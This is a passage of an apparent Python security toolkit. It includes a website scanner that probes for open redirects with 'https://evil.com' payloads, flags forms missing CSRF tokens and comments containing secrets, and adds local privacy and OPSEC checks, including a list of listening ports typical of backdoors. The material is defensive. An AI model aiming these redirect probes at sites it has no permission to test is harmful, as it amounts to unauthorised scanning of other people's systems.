            ("?url=https://evil.com", "Open Redirect via url param"),
            ("?redirect=https://evil.com", "Open Redirect via redirect param"),
            ("?next=https://evil.com", "Open Redirect via next param"),
            ("?return=https://evil.com", "Open Redirect via return param"),
        ]
        target_host = urllib.parse.urlparse(base_url).hostname
        for payload, desc in redirect_payloads:
            total_checks += 1
            try:
                url = base_url + payload
                opener = urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0")
                resp = opener.open(req, timeout=5)
                final_host = urllib.parse.urlparse(resp.url).hostname
                if final_host and final_host != target_host and "evil.com" in final_host:
                    finding("HIGH", "Open Redirect", desc)
            except Exception:
                pass
    except Exception:
        pass

    section_end()

    print(f"\n{C.CYAN}[7/7] Page Content Analysis...{C.RESET}")
    sys.stdout.flush()
    _, body = fetch(base_url)
    if body:
        total_checks += 1
        forms = re.findall(r"<form[^>]*>", body, re.IGNORECASE)
        forms_without_csrf = 0
        for form in forms:
            if "csrf" not in body[body.find(form):body.find(form)+2000].lower() and "token" not in body[body.find(form):body.find(form)+2000].lower():
                forms_without_csrf += 1
        if forms_without_csrf > 0:
            finding("HIGH", "CSRF", f"{forms_without_csrf} form(s) without CSRF token detected")

        total_checks += 1
        inline_scripts = re.findall(r"<script[^>]*>[^<]+</script>", body, re.IGNORECASE)
        if inline_scripts:
            finding("INFO", "Inline Scripts", f"{len(inline_scripts)} inline script(s) found (CSP should restrict)")

        total_checks += 1
        mixed = re.findall(r'(src|href|action)=["\']http://', body, re.IGNORECASE)
        if mixed and base_url.startswith("https"):
            finding("MEDIUM", "Mixed Content", f"{len(mixed)} HTTP resource(s) loaded on HTTPS page")

        total_checks += 1
        comments = re.findall(r"<!--[\s\S]*?-->", body)
        sensitive_in_comments = []
        for comment in comments:
            cl = comment.lower()
            if any(kw in cl for kw in ["password", "todo", "fixme", "hack", "bug", "secret", "key", "token", "api", "debug", "admin", "credentials"]):
                sensitive_in_comments.append(comment[:80].strip())
        if sensitive_in_comments:
            finding("MEDIUM", "HTML Comments", f"{len(sensitive_in_comments)} comment(s) with sensitive keywords")
            for c in sensitive_in_comments[:3]:
                print(f"    {C.DIM}{c}...{C.RESET}")

        total_checks += 1
        body_no_placeholders = re.sub(r'placeholder\s*=\s*["\'][^"\']*["\']', '', body, flags=re.IGNORECASE)
        body_no_placeholders = re.sub(r'example\.com|example\.org|example\.net', '', body_no_placeholders)
        emails = set(re.findall(r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}", body_no_placeholders))
        emails = {e for e in emails if not e.endswith((".png", ".jpg", ".gif", ".svg", ".woff", ".woff2"))}
        if emails:
            finding("LOW", "Email Disclosure", f"{len(emails)} email(s) found: {', '.join(list(emails)[:5])}")

        total_checks += 1
        version_patterns = [
            (r"wordpress\s*([\d.]+)", "WordPress"),
            (r"wp-content", "WordPress (detected)"),
            (r"joomla", "Joomla"),
            (r"drupal", "Drupal"),
            (r"shopify", "Shopify"),
            (r"jquery[/-]?([\d.]+)", "jQuery"),
            (r"bootstrap[/-]?([\d.]+)", "Bootstrap"),
        ]
        for pattern, tech in version_patterns:
            match = re.search(pattern, body, re.IGNORECASE)
            if match:
                ver = match.group(1) if match.lastindex else ""
                finding("INFO", "Technology", f"{tech} {ver} detected")

    section_end()

    crit = len([f for f in findings if f[0] == "CRITICAL"])
    high = len([f for f in findings if f[0] == "HIGH"])
    med = len([f for f in findings if f[0] == "MEDIUM"])
    low = len([f for f in findings if f[0] == "LOW"])
    info = len([f for f in findings if f[0] == "INFO"])
    real_issues = crit + high + med + low
    total_findings = len(findings)

    if real_issues == 0:
        score = "A+"
        score_color = C.GREEN + C.BOLD
        grade_bar = f"{C.GREEN}{'|' * 20}{C.RESET}"
    elif crit == 0 and high == 0 and med == 0:
        score = "A"
        score_color = C.GREEN + C.BOLD
        grade_bar = f"{C.GREEN}{'|' * 18}{C.DIM}{'|' * 2}{C.RESET}"
    elif crit == 0 and high == 0:
        score = "B"
        score_color = C.GREEN
        grade_bar = f"{C.GREEN}{'|' * 14}{C.DIM}{'|' * 6}{C.RESET}"
    elif crit == 0 and high <= 2:
        score = "C"
        score_color = C.YELLOW
        grade_bar = f"{C.YELLOW}{'|' * 10}{C.DIM}{'|' * 10}{C.RESET}"
    elif crit == 0:
        score = "D"
        score_color = C.RED
        grade_bar = f"{C.RED}{'|' * 6}{C.DIM}{'|' * 14}{C.RESET}"
    else:
        score = "F"
        score_color = C.RED + C.BOLD
        grade_bar = f"{C.RED}{'|' * 3}{C.DIM}{'|' * 17}{C.RESET}"

    w = 70
    print(f"\n{C.RED}{'=' * w}{C.RESET}")
    print(f"{C.RED}{C.BOLD}  SCAN REPORT - {base_url}{C.RESET}")
    print(f"{C.RED}{'=' * w}{C.RESET}")
    print()
    print(f"  {C.BOLD}Security Grade:{C.RESET}  {score_color}  {score}  {C.RESET}  [{grade_bar}]")
    print()

    # ── severity overview table ──
    print(f"  {C.RED}{'_' * 44}{C.RESET}")
    print(f"  {C.RED}|{C.BOLD}{'SEVERITY':^14}|{'COUNT':^10}|{'STATUS':^16}{C.RESET}{C.RED}|{C.RESET}")
    print(f"  {C.RED}|{'-' * 14}|{'-' * 10}|{'-' * 16}|{C.RESET}")
    sev_rows = [
        ("CRITICAL", crit, C.RED + C.BOLD),
        ("HIGH", high, C.RED),
        ("MEDIUM", med, C.YELLOW),
        ("LOW", low, C.CYAN),
        ("INFO", info, C.DIM),
    ]
    for label, count, color in sev_rows:
        if label == "INFO":
            status = "NOTE" if count > 0 else "-"
            status_c = C.DIM if count > 0 else C.DIM
        else:
            status = "FAIL" if count > 0 else "PASS"
            status_c = color if count > 0 else C.GREEN
        print(f"  {C.RED}|{color} {label:^12} {C.RESET}{C.RED}|{C.RESET} {count:^8} {C.RED}|{status_c} {status:^14} {C.RESET}{C.RED}|{C.RESET}")
    print(f"  {C.RED}|{'_' * 14}|{'_' * 10}|{'_' * 16}|{C.RESET}")
    print()
    print(f"  {C.BOLD}Total checks:{C.RESET}  {total_checks}")
    print(f"  {C.BOLD}Issues found:{C.RESET}  {real_issues}  {C.DIM}(+{info} info){C.RESET}")
    print()

    # ── full findings list ──
    if findings:
        print(f"  {C.RED}{'_' * (w - 4)}{C.RESET}")
        print(f"  {C.RED}|{C.BOLD}{'#':^4}|{'SEVERITY':^10}|{'CATEGORY':^14}|{'DETAIL':<{w - 36}}{C.RESET}{C.RED}|{C.RESET}")
        print(f"  {C.RED}|{'-' * 4}|{'-' * 10}|{'-' * 14}|{'-' * (w - 36)}|{C.RESET}")
        sev_colors = {
            "CRITICAL": C.RED + C.BOLD,
            "HIGH": C.RED,
            "MEDIUM": C.YELLOW,
            "LOW": C.CYAN,
            "INFO": C.DIM,
        }
        sev_order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}
        sorted_findings = sorted(findings, key=lambda f: sev_order.get(f[0], 5))
        detail_w = w - 36
        for idx, (sev, cat, detail) in enumerate(sorted_findings, 1):
            sc = sev_colors.get(sev, "")
            det = detail[:detail_w - 1] if len(detail) > detail_w - 1 else detail
            print(f"  {C.RED}|{C.RESET}{idx:^4}{C.RED}|{sc} {sev:^8} {C.RESET}{C.RED}|{C.RESET} {cat:<12} {C.RED}|{C.RESET} {det:<{detail_w - 2}} {C.RED}|{C.RESET}")
            if len(detail) > detail_w - 1:
                rest = detail[detail_w - 1:]
                print(f"  {C.RED}|{C.RESET}    {C.RED}|{C.RESET}          {C.RED}|{C.RESET}              {C.RED}|{C.RESET} {rest:<{detail_w - 2}} {C.RED}|{C.RESET}")
        print(f"  {C.RED}|{'_' * 4}|{'_' * 10}|{'_' * 14}|{'_' * (w - 36)}|{C.RESET}")
    print()

    # ── verdict message ──
    if crit > 0:
        print(f"  {C.RED}{C.BOLD}[!!!] CRITICAL vulnerabilities detected!{C.RESET}")
        print(f"  {C.RED}Immediate action required. System is at serious risk.{C.RESET}")
    elif high > 0:
        print(f"  {C.RED}[!!] HIGH severity issues found.{C.RESET}")
        print(f"  {C.RED}Review and fix these issues as soon as possible.{C.RESET}")
    elif med > 0:
        print(f"  {C.YELLOW}[!] MEDIUM severity issues found.{C.RESET}")
        print(f"  {C.YELLOW}Consider fixing these to improve security posture.{C.RESET}")
    elif low > 0:
        print(f"  {C.GREEN}[+] No major issues found. Minor improvements possible.{C.RESET}")
    else:
        print(f"  {C.GREEN}{C.BOLD}[+] Excellent! No vulnerabilities detected.{C.RESET}")
        print(f"  {C.GREEN}All checks passed. Keep up the good security practices.{C.RESET}")

    print(f"\n{C.RED}{'=' * w}{C.RESET}")


def geo_ip():
    header("GEO IP LOOKUP")
    ip = _clean_domain(input(f"{C.GREEN}[+] IP address (ENTER = your IP): {C.RESET}"))

    try:
        url = f"http://ip-api.com/json/{ip}" if ip else "http://ip-api.com/json/"
        req = urllib.request.Request(url)
        req.add_header("User-Agent", "Mozilla/5.0")
        resp = urllib.request.urlopen(req, timeout=10)
        data = json.loads(resp.read().decode())

        if data.get("status") == "success":
            fields = [
                ("IP", "query"), ("Country", "country"), ("Region", "regionName"),
                ("City", "city"), ("ZIP", "zip"), ("ISP", "isp"),
                ("Organization", "org"), ("AS", "as"),
                ("Latitude", "lat"), ("Longitude", "lon"), ("Timezone", "timezone"),
            ]
            for label, key in fields:
                print(f"  {C.CYAN}{label:15}{C.RESET} {data.get(key, 'N/A')}")
        else:
            print(f"{C.RED}[-] Failed: {data.get('message', 'unknown')}{C.RESET}")
    except Exception as e:
        print(f"{C.RED}[-] Error: {e}{C.RESET}")


def check_my_ip():
    header("YOUR PUBLIC IP")
    services = [
        "https://api.ipify.org?format=json",
        "https://httpbin.org/ip",
        "http://ip-api.com/json/",
    ]

    for svc in services:
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE

            req = urllib.request.Request(svc)
            req.add_header("User-Agent", "Mozilla/5.0")
            resp = urllib.request.urlopen(req, timeout=10, context=ctx)
            data = json.loads(resp.read().decode())

            ip = data.get("ip") or data.get("origin") or data.get("query")
            print(f"  {C.GREEN}[{svc.split('/')[2]}]{C.RESET} {ip}")
        except Exception as e:
            print(f"  {C.RED}[{svc.split('/')[2]}]{C.RESET} Error: {e}")


def dns_leak_test():
    header("DNS LEAK TEST")
    print(f"{C.YELLOW}[*] Testing DNS servers...{C.RESET}\n")

    dns_servers = []
    try:
        if os.name == "nt":
            result = _run(["ipconfig", "/all"], capture_output=True, timeout=10)
            output = result.stdout
            for line in output.split("\n"):
                if "DNS" in line and ":" in line:
                    dns_servers.extend(re.findall(r"\d+\.\d+\.\d+\.\d+", line))
        else:
            try:
                with open("/etc/resolv.conf") as f:
                    for line in f:
                        if line.strip().startswith("nameserver"):
                            dns_servers.append(line.split()[1])
            except FileNotFoundError:
                pass
    except Exception:
        pass

    if dns_servers:
        seen = []
        for dns in dns_servers:
            if dns not in seen:
                seen.append(dns)
                try:
                    url = f"http://ip-api.com/json/{dns}"
                    req = urllib.request.Request(url)
                    req.add_header("User-Agent", "Mozilla/5.0")
                    resp = urllib.request.urlopen(req, timeout=5)
                    data = json.loads(resp.read().decode())
                    print(f"  {C.CYAN}DNS Server:{C.RESET} {dns}")
                    print(f"    Country: {data.get('country', '?')}, ISP: {data.get('isp', '?')}")
                except Exception:
                    print(f"  {C.CYAN}DNS Server:{C.RESET} {dns}")
        print()

    print(f"  {C.CYAN}DNS Resolution Test:{C.RESET}")
    for domain, _ in [("google.com", "8.8.8.8"), ("cloudflare.com", "1.1.1.1"), ("opendns.com", "208.67.222.222")]:
        try:
            ip = socket.gethostbyname(domain)
            print(f"    {domain} -> {ip}")
        except Exception:
            print(f"    {domain} -> {C.RED}FAILED{C.RESET}")

    if not dns_servers:
        print(f"\n  {C.YELLOW}[!] Could not detect DNS servers.{C.RESET}")
    else:
        print(f"\n  {C.YELLOW}[!] If DNS servers don't belong to your VPN/proxy, you have a DNS leak!{C.RESET}")


def mac_info():
    header("MAC ADDRESS INFO")
    print(f"{C.YELLOW}[*] Fetching network interface info...{C.RESET}\n")

    try:
        if os.name == "nt":
            result = _run(["getmac", "/v", "/fo", "list"])
            print(f"{C.WHITE}{result.stdout}{C.RESET}")

            result2 = _run(["ipconfig", "/all"])
            output2 = result2.stdout
            seen = set()
            for match in re.finditer(r"(([0-9A-Fa-f]{2}[:-]){5}[0-9A-Fa-f]{2})", output2):
                mac = match.group(0)
                if mac not in seen:
                    seen.add(mac)
                    oui = mac.replace("-", ":").upper()[:8]
                    print(f"    {C.GREEN}{mac}{C.RESET} (OUI: {oui})")
        else:
            result = _run(["ip", "link", "show"], capture_output=True, text=True, timeout=10)
            print(f"{C.WHITE}{result.stdout}{C.RESET}")
    except Exception as e:
        print(f"{C.RED}[-] Error: {e}{C.RESET}")


def metadata_check():
    header("FILE METADATA CHECKER")
    filepath = input(f"{C.GREEN}[+] File path: {C.RESET}").strip()
    if not filepath or not os.path.exists(filepath):
        print(f"{C.RED}[-] File not found.{C.RESET}")
        return

    stat = os.stat(filepath)
    print(f"\n  {C.CYAN}File:{C.RESET} {os.path.basename(filepath)}")
    print(f"  {C.CYAN}Path:{C.RESET} {os.path.abspath(filepath)}")
    print(f"  {C.CYAN}Size:{C.RESET} {stat.st_size} bytes ({stat.st_size / 1024:.1f} KB)")
    print(f"  {C.CYAN}Created:{C.RESET} {datetime.fromtimestamp(stat.st_ctime)}")
    print(f"  {C.CYAN}Modified:{C.RESET} {datetime.fromtimestamp(stat.st_mtime)}")
    print(f"  {C.CYAN}Accessed:{C.RESET} {datetime.fromtimestamp(stat.st_atime)}")

    print(f"\n  {C.CYAN}Hashes:{C.RESET}")
    try:
        with open(filepath, "rb") as f:
            data = f.read()
        print(f"    MD5:    {hashlib.md5(data).hexdigest()}")
        print(f"    SHA1:   {hashlib.sha1(data).hexdigest()}")
        print(f"    SHA256: {hashlib.sha256(data).hexdigest()}")
    except Exception as e:
        print(f"    {C.RED}Error: {e}{C.RESET}")

    if filepath.lower().endswith((".jpg", ".jpeg", ".png", ".gif", ".tiff")):
        try:
            from PIL import Image
            from PIL.ExifTags import TAGS
            img = Image.open(filepath)
            exif_data = img._getexif()
            if exif_data:
                print(f"\n  {C.CYAN}EXIF Data:{C.RESET}")
                for tag_id, value in exif_data.items():
                    print(f"    {TAGS.get(tag_id, tag_id)}: {value}")
            else:
                print(f"  {C.GREEN}[+] No EXIF data found.{C.RESET}")
        except ImportError:
            print(f"\n  {C.YELLOW}[!] Install Pillow for EXIF reading: pip install Pillow{C.RESET}")
        except Exception:
            pass


def password_generator():
    header("PASSWORD GENERATOR")
    length = input(f"{C.GREEN}[+] Password length [{C.YELLOW}24{C.GREEN}]: {C.RESET}").strip()
    length = int(length) if length else 24
    count = input(f"{C.GREEN}[+] How many [{C.YELLOW}5{C.GREEN}]: {C.RESET}").strip()
    count = int(count) if count else 5

    chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()-_=+[]{}|;:,.<>?"

    print(f"\n  {C.CYAN}Generated passwords:{C.RESET}\n")
    for i in range(count):
        pwd = "".join(random.SystemRandom().choice(chars) for _ in range(length))
        entropy = len(pwd) * 6.5
        print(f"  {C.GREEN}{i+1}.{C.RESET} {pwd}  {C.DIM}(~{entropy:.0f} bit){C.RESET}")


def hash_tool():
    header("HASH TOOL")
    print(f"  {C.CYAN}1.{C.RESET} Hash text")
    print(f"  {C.CYAN}2.{C.RESET} Hash file")
    print(f"  {C.CYAN}3.{C.RESET} Identify hash")

    choice = input(f"\n{C.GREEN}[+] Choice: {C.RESET}").strip()

    if choice == "1":
        text = input(f"{C.GREEN}[+] Text to hash: {C.RESET}").strip()
        data = text.encode()
        print(f"\n  MD5:    {hashlib.md5(data).hexdigest()}")
        print(f"  SHA1:   {hashlib.sha1(data).hexdigest()}")
        print(f"  SHA256: {hashlib.sha256(data).hexdigest()}")
        print(f"  SHA512: {hashlib.sha512(data).hexdigest()}")

    elif choice == "2":
        filepath = input(f"{C.GREEN}[+] File path: {C.RESET}").strip()
        if os.path.exists(filepath):
            with open(filepath, "rb") as f:
                data = f.read()
            print(f"\n  MD5:    {hashlib.md5(data).hexdigest()}")
            print(f"  SHA1:   {hashlib.sha1(data).hexdigest()}")
            print(f"  SHA256: {hashlib.sha256(data).hexdigest()}")
        else:
            print(f"{C.RED}[-] File not found.{C.RESET}")

    elif choice == "3":
        h = input(f"{C.GREEN}[+] Enter hash: {C.RESET}").strip()
        types = {32: "MD5", 40: "SHA-1", 56: "SHA-224", 64: "SHA-256", 96: "SHA-384", 128: "SHA-512"}
        if len(h) in types:
            print(f"\n  {C.GREEN}[*] Probable type: {types[len(h)]}{C.RESET} (length: {len(h)} chars)")
        else:
            print(f"\n  {C.YELLOW}[?] Unknown hash type (length: {len(h)} chars){C.RESET}")


def system_info():
    header("SYSTEM INFO")
    info = {
        "System": platform.system(),
        "Version": platform.version(),
        "Architecture": platform.machine(),
        "Processor": platform.processor(),
        "Hostname": socket.gethostname(),
        "User": os.environ.get("USERNAME") or os.environ.get("USER", "N/A"),
        "Python": platform.python_version(),
        "CWD": os.getcwd(),
    }

    for key, val in info.items():
        print(f"  {C.CYAN}{key:20}{C.RESET} {val}")

    print(f"\n  {C.CYAN}Local IP Addresses:{C.RESET}")
    try:
        ips = socket.getaddrinfo(socket.gethostname(), None)
        seen = set()
        for ip_info in ips:
            ip = ip_info[4][0]
            if ip not in seen and not ip.startswith("::"):
                seen.add(ip)
                print(f"    {ip}")
    except Exception:
        pass


def connection_check():
    header("ACTIVE CONNECTIONS")
    print(f"{C.YELLOW}[*] Fetching active connections...{C.RESET}\n")
    try:
        if os.name == "nt":
            result = _run(["netstat", "-an"], capture_output=True, text=True, timeout=15)
        else:
            result = _run(["netstat", "-tuln"], capture_output=True, text=True, timeout=15)

        lines = result.stdout.strip().split("\n")
        for line in lines:
            if "ESTABLISHED" in line or "LISTEN" in line or "Proto" in line or "Active" in line:
                print(f"  {C.WHITE}{line}{C.RESET}")

        total = len([l for l in lines if "ESTABLISHED" in l])
        listen = len([l for l in lines if "LISTEN" in l])
        print(f"\n  {C.CYAN}ESTABLISHED: {total}, LISTENING: {listen}{C.RESET}")
    except Exception as e:
        print(f"{C.RED}[-] Error: {e}{C.RESET}")


def opsec_check():
    header("OPSEC FULL CHECK")
    print(f"{C.YELLOW}[*] Running full OPSEC analysis on your system...{C.RESET}")
    print(f"{C.YELLOW}[*] This checks how trackable you are right now.{C.RESET}\n")

    findings = []
    section_count = 0
    total_checks = 0

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    def finding(severity, category, detail):
        nonlocal section_count
        findings.append((severity, category, detail))
        section_count += 1
        colors = {"CRITICAL": C.RED + C.BOLD, "HIGH": C.RED, "MEDIUM": C.YELLOW, "LOW": C.CYAN, "INFO": C.DIM}
        color = colors.get(severity, C.WHITE)
        print(f"  {color}[{severity}]{C.RESET} {category}: {detail}")

    def passed(detail):
        print(f"  {C.GREEN}[PASS]{C.RESET} {detail}")

    def section_end():
        nonlocal section_count
        if section_count == 0:
            print(f"  {C.GREEN}[OK] No issues found{C.RESET}")
        else:
            sev_list = [f[0] for f in findings[-section_count:]]
            worst = "INFO"
            for s in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
                if s in sev_list:
                    worst = s
                    break
            colors = {"CRITICAL": C.RED + C.BOLD, "HIGH": C.RED, "MEDIUM": C.YELLOW, "LOW": C.CYAN, "INFO": C.DIM}
            print(f"  {colors[worst]}--- {section_count} issue(s){C.RESET}")
        section_count = 0

    # ── 1. IP & VPN ─────────────────────────────────────────────────
    print(f"{C.CYAN}[1/12] IP Address & VPN Detection...{C.RESET}")
    sys.stdout.flush()
    real_ip = None
    ip_data = None
    try:
        req = urllib.request.Request("http://ip-api.com/json/?fields=status,message,country,regionName,city,zip,lat,lon,timezone,isp,org,as,proxy,hosting,query")
        req.add_header("User-Agent", "Mozilla/5.0")
        resp = urllib.request.urlopen(req, timeout=10)
        ip_data = json.loads(resp.read().decode())
        real_ip = ip_data.get("query", "?")

        total_checks += 1
        print(f"  {C.WHITE}Your IP: {C.BOLD}{real_ip}{C.RESET}")
        print(f"  {C.WHITE}Location: {ip_data.get('city','?')}, {ip_data.get('regionName','?')}, {ip_data.get('country','?')}{C.RESET}")
        print(f"  {C.WHITE}ISP: {ip_data.get('isp','?')}{C.RESET}")
        print(f"  {C.WHITE}Organization: {ip_data.get('org','?')}{C.RESET}")
        print(f"  {C.WHITE}AS: {ip_data.get('as','?')}{C.RESET}")

        total_checks += 1
        is_proxy = ip_data.get("proxy", False)
        is_hosting = ip_data.get("hosting", False)

        if is_proxy:
            passed("VPN/Proxy detected - your real IP is hidden")
        elif is_hosting:
            passed("Hosting/datacenter IP detected - likely VPN/VPS")
        else:
            finding("CRITICAL", "No VPN", f"Direct connection from ISP ({ip_data.get('isp','?')}) - your real IP {real_ip} is exposed")

        total_checks += 1
        ip2 = None
        try:
            req2 = urllib.request.Request("https://api.ipify.org?format=json")
            req2.add_header("User-Agent", "Mozilla/5.0")
            resp2 = urllib.request.urlopen(req2, timeout=10, context=ctx)
            ip2 = json.loads(resp2.read().decode()).get("ip")
        except Exception:
            pass
        if ip2 and ip2 != real_ip:
            finding("HIGH", "IP Mismatch", f"Different IPs from different services: {real_ip} vs {ip2}")
        elif ip2:
            passed("IP consistent across services")

    except Exception as e:
        finding("MEDIUM", "IP Check", f"Could not fetch IP info: {e}")

    section_end()

    # ── 2. DNS Leak ─────────────────────────────────────────────────
    print(f"\n{C.CYAN}[2/12] DNS Leak Analysis...{C.RESET}")
    sys.stdout.flush()
    dns_servers = []
    try:
        if os.name == "nt":
            result = _run(["ipconfig", "/all"], capture_output=True, timeout=10)
            output = result.stdout
            for line in output.split("\n"):
                if "DNS" in line and ":" in line:
                    dns_servers.extend(re.findall(r"\d+\.\d+\.\d+\.\d+", line))
        else:
            try:
                with open("/etc/resolv.conf") as f:
                    for line in f:
                        if line.strip().startswith("nameserver"):
                            dns_servers.append(line.split()[1])
            except FileNotFoundError:
                pass

        dns_servers = list(dict.fromkeys(dns_servers))

        if dns_servers:
            for dns in dns_servers:
                total_checks += 1
                try:
                    url = f"http://ip-api.com/json/{dns}?fields=country,isp,org"
                    req = urllib.request.Request(url)
                    req.add_header("User-Agent", "Mozilla/5.0")
                    resp = urllib.request.urlopen(req, timeout=5)
                    data = json.loads(resp.read().decode())
                    dns_isp = data.get("isp", "?")
                    dns_country = data.get("country", "?")
                    print(f"  {C.WHITE}DNS: {dns} ({dns_isp}, {dns_country}){C.RESET}")

                    if ip_data:
                        my_isp = ip_data.get("isp", "").lower()
                        if my_isp and my_isp in dns_isp.lower() and not ip_data.get("proxy", False):
                            passed(f"DNS matches ISP (no VPN expected)")
                        elif ip_data.get("proxy", False) and my_isp not in dns_isp.lower():
                            passed(f"DNS belongs to different provider than ISP")
                        elif ip_data.get("proxy", False) and my_isp in dns_isp.lower():
                            finding("CRITICAL", "DNS Leak", f"DNS server {dns} belongs to your ISP ({dns_isp}) despite VPN - DNS LEAK!")
                except Exception:
                    print(f"  {C.WHITE}DNS: {dns} (could not resolve){C.RESET}")
        else:
            finding("MEDIUM", "DNS", "Could not detect DNS servers")

        total_checks += 1
        try:
            test_domains = ["google.com", "cloudflare.com"]
            for td in test_domains:
                socket.gethostbyname(td)
            passed("DNS resolution working")
        except Exception:
            finding("HIGH", "DNS", "DNS resolution failing - possible DNS block")

    except Exception as e:
        finding("MEDIUM", "DNS", f"DNS check error: {e}")

    section_end()

    # ── 3. WebRTC Leak Simulation ───────────────────────────────────
    print(f"\n{C.CYAN}[3/12] WebRTC Leak Risk...{C.RESET}")
    sys.stdout.flush()
    total_checks += 1
    local_ips = set()
    try:
        ips = socket.getaddrinfo(socket.gethostname(), None)
        for ip_info in ips:
            ip = ip_info[4][0]
            if not ip.startswith("::") and not ip.startswith("fe80"):
                local_ips.add(ip)
    except Exception:
        pass

    if local_ips:
        private_ips = [ip for ip in local_ips if ip.startswith(("10.", "172.16.", "172.17.", "172.18.", "172.19.", "172.2", "172.30.", "172.31.", "192.168.", "127."))]
        public_ips = [ip for ip in local_ips if ip not in private_ips]

        for ip in private_ips:
            print(f"  {C.WHITE}Local IP: {ip} (private){C.RESET}")
        for ip in public_ips:
            print(f"  {C.WHITE}Local IP: {ip} (public!){C.RESET}")

        if public_ips:
            finding("HIGH", "WebRTC Risk", f"Public IP {', '.join(public_ips)} visible locally - WebRTC in browser WILL leak this")
        else:
            finding("MEDIUM", "WebRTC Risk", f"Private IPs {', '.join(private_ips)} can leak via WebRTC revealing your subnet")
        print(f"  {C.DIM}  Tip: Disable WebRTC in browser or use extension{C.RESET}")
    else:
        passed("No local IPs detected")

    section_end()

    # ── 4. System Fingerprint ───────────────────────────────────────
    print(f"\n{C.CYAN}[4/12] System Fingerprint Exposure...{C.RESET}")
    sys.stdout.flush()

    total_checks += 1
    hostname = socket.gethostname()
    if any(kw in hostname.lower() for kw in [os.environ.get("USERNAME", "").lower(), os.environ.get("USER", "").lower()]) and len(os.environ.get("USERNAME", os.environ.get("USER", ""))) > 2:
        finding("HIGH", "Hostname", f"Hostname '{hostname}' contains your username - identifies you on networks")
    else:
        passed(f"Hostname '{hostname}' does not contain obvious personal info")

    total_checks += 1
    username = os.environ.get("USERNAME") or os.environ.get("USER", "")
    real_name_indicators = len(username) > 4 and not any(c.isdigit() for c in username) and username.lower() not in ["admin", "user", "root", "test"]
    if real_name_indicators:
        finding("MEDIUM", "Username", f"Username '{username}' may be your real name - exposed in file metadata, logs")
    else:
        passed(f"Username '{username}' is generic")

    total_checks += 1
    sys_info = f"{platform.system()} {platform.version()} {platform.machine()}"
    print(f"  {C.WHITE}OS Fingerprint: {sys_info}{C.RESET}")
    finding("INFO", "OS Fingerprint", f"Websites can detect: {platform.system()} {platform.machine()} via User-Agent & JS")

    total_checks += 1
    cpu = platform.processor()
    if cpu:
        print(f"  {C.WHITE}CPU: {cpu}{C.RESET}")
        finding("INFO", "Hardware", "CPU info can be fingerprinted via JavaScript performance timing")

    total_checks += 1
    try:
        if os.name == "nt":
            result = _run(["wmic", "path", "win32_videocontroller", "get", "name"], capture_output=True, timeout=10)
            gpu = result.stdout.strip().split("\n")
            gpu = [g.strip() for g in gpu if g.strip() and "Name" not in g]
            if gpu:
                print(f"  {C.WHITE}GPU: {gpu[0]}{C.RESET}")
                finding("INFO", "Hardware", f"GPU '{gpu[0]}' - detectable via WebGL fingerprinting")
    except Exception:
        pass

    section_end()

    # ── 5. Network Interfaces ───────────────────────────────────────
    print(f"\n{C.CYAN}[5/12] Network Interface Analysis...{C.RESET}")
    sys.stdout.flush()
    try:
        if os.name == "nt":
            result = _run(["ipconfig", "/all"], capture_output=True, timeout=10)
            output = result.stdout

            total_checks += 1
            macs = set(re.findall(r"(([0-9A-Fa-f]{2}[:-]){5}[0-9A-Fa-f]{2})", output))
            mac_list = [m[0] for m in macs if m[0] != "00-00-00-00-00-00"]
            if mac_list:
                for mac in mac_list:
                    oui = mac[:8].replace("-", ":").upper()
                    print(f"  {C.WHITE}MAC: {mac} (OUI: {oui}){C.RESET}")
                finding("MEDIUM", "MAC Address", f"{len(mac_list)} MAC(s) found - trackable on local network, captive portals")
                print(f"  {C.DIM}  Tip: Use MAC randomization if your OS supports it{C.RESET}")

            total_checks += 1
            adapters = re.findall(r"Description.*?:\s*(.+)", output)
            wifi_adapters = [a.strip() for a in adapters if any(kw in a.lower() for kw in ["wi-fi", "wifi", "wireless", "wlan"])]
            if wifi_adapters:
                finding("LOW", "WiFi Adapter", f"WiFi detected: {wifi_adapters[0]} - SSIDs can be used for geolocation")
            else:
                passed("No WiFi adapter detected")

            total_checks += 1
            if "VPN" in output or "TAP" in output or "TUN" in output or "WireGuard" in output:
                passed("VPN adapter detected in network interfaces")
            elif ip_data and ip_data.get("proxy", False):
                passed("VPN detected at IP level (no local adapter found)")
            else:
                finding("MEDIUM", "VPN Adapter", "No VPN adapter found in network interfaces")
        else:
            result = _run(["ip", "link", "show"], capture_output=True, text=True, timeout=10)
            print(f"  {C.WHITE}{result.stdout[:500]}{C.RESET}")
    except Exception as e:
        finding("LOW", "Network", f"Could not check interfaces: {e}")

    section_end()

    # ── 6. Active Connections ───────────────────────────────────────
    print(f"\n{C.CYAN}[6/12] Suspicious Connections...{C.RESET}")
    sys.stdout.flush()
    try:
        if os.name == "nt":
            result = _run(["netstat", "-an"], capture_output=True, text=True, timeout=15)
        else:
            result = _run(["netstat", "-tuln"], capture_output=True, text=True, timeout=15)

        lines = result.stdout.strip().split("\n")
        established = [l for l in lines if "ESTABLISHED" in l]
        listening = [l for l in lines if "LISTEN" in l]

        total_checks += 1
        print(f"  {C.WHITE}Active connections: {len(established)} ESTABLISHED, {len(listening)} LISTENING{C.RESET}")

        total_checks += 1
        external_conns = []
        for line in established:
            parts = line.split()
            for p in parts:
                ip_match = re.match(r"(\d+\.\d+\.\d+\.\d+):", p)
                if ip_match:
                    ip = ip_match.group(1)
                    if not ip.startswith(("127.", "0.", "10.", "172.16.", "192.168.")):
                        external_conns.append(ip)

        unique_external = list(set(external_conns))
        if len(unique_external) > 20:
            finding("MEDIUM", "Connections", f"{len(unique_external)} unique external IPs - high number of connections")
        else:
            passed(f"{len(unique_external)} unique external connections (normal range)")

        total_checks += 1
        suspicious_ports = []
        for line in listening:
            port_match = re.findall(r":(\d+)", line)
            for port in port_match:
                port = int(port)
                if port in [4444, 5555, 6666, 1337, 31337, 12345, 54321, 9001, 8888]:
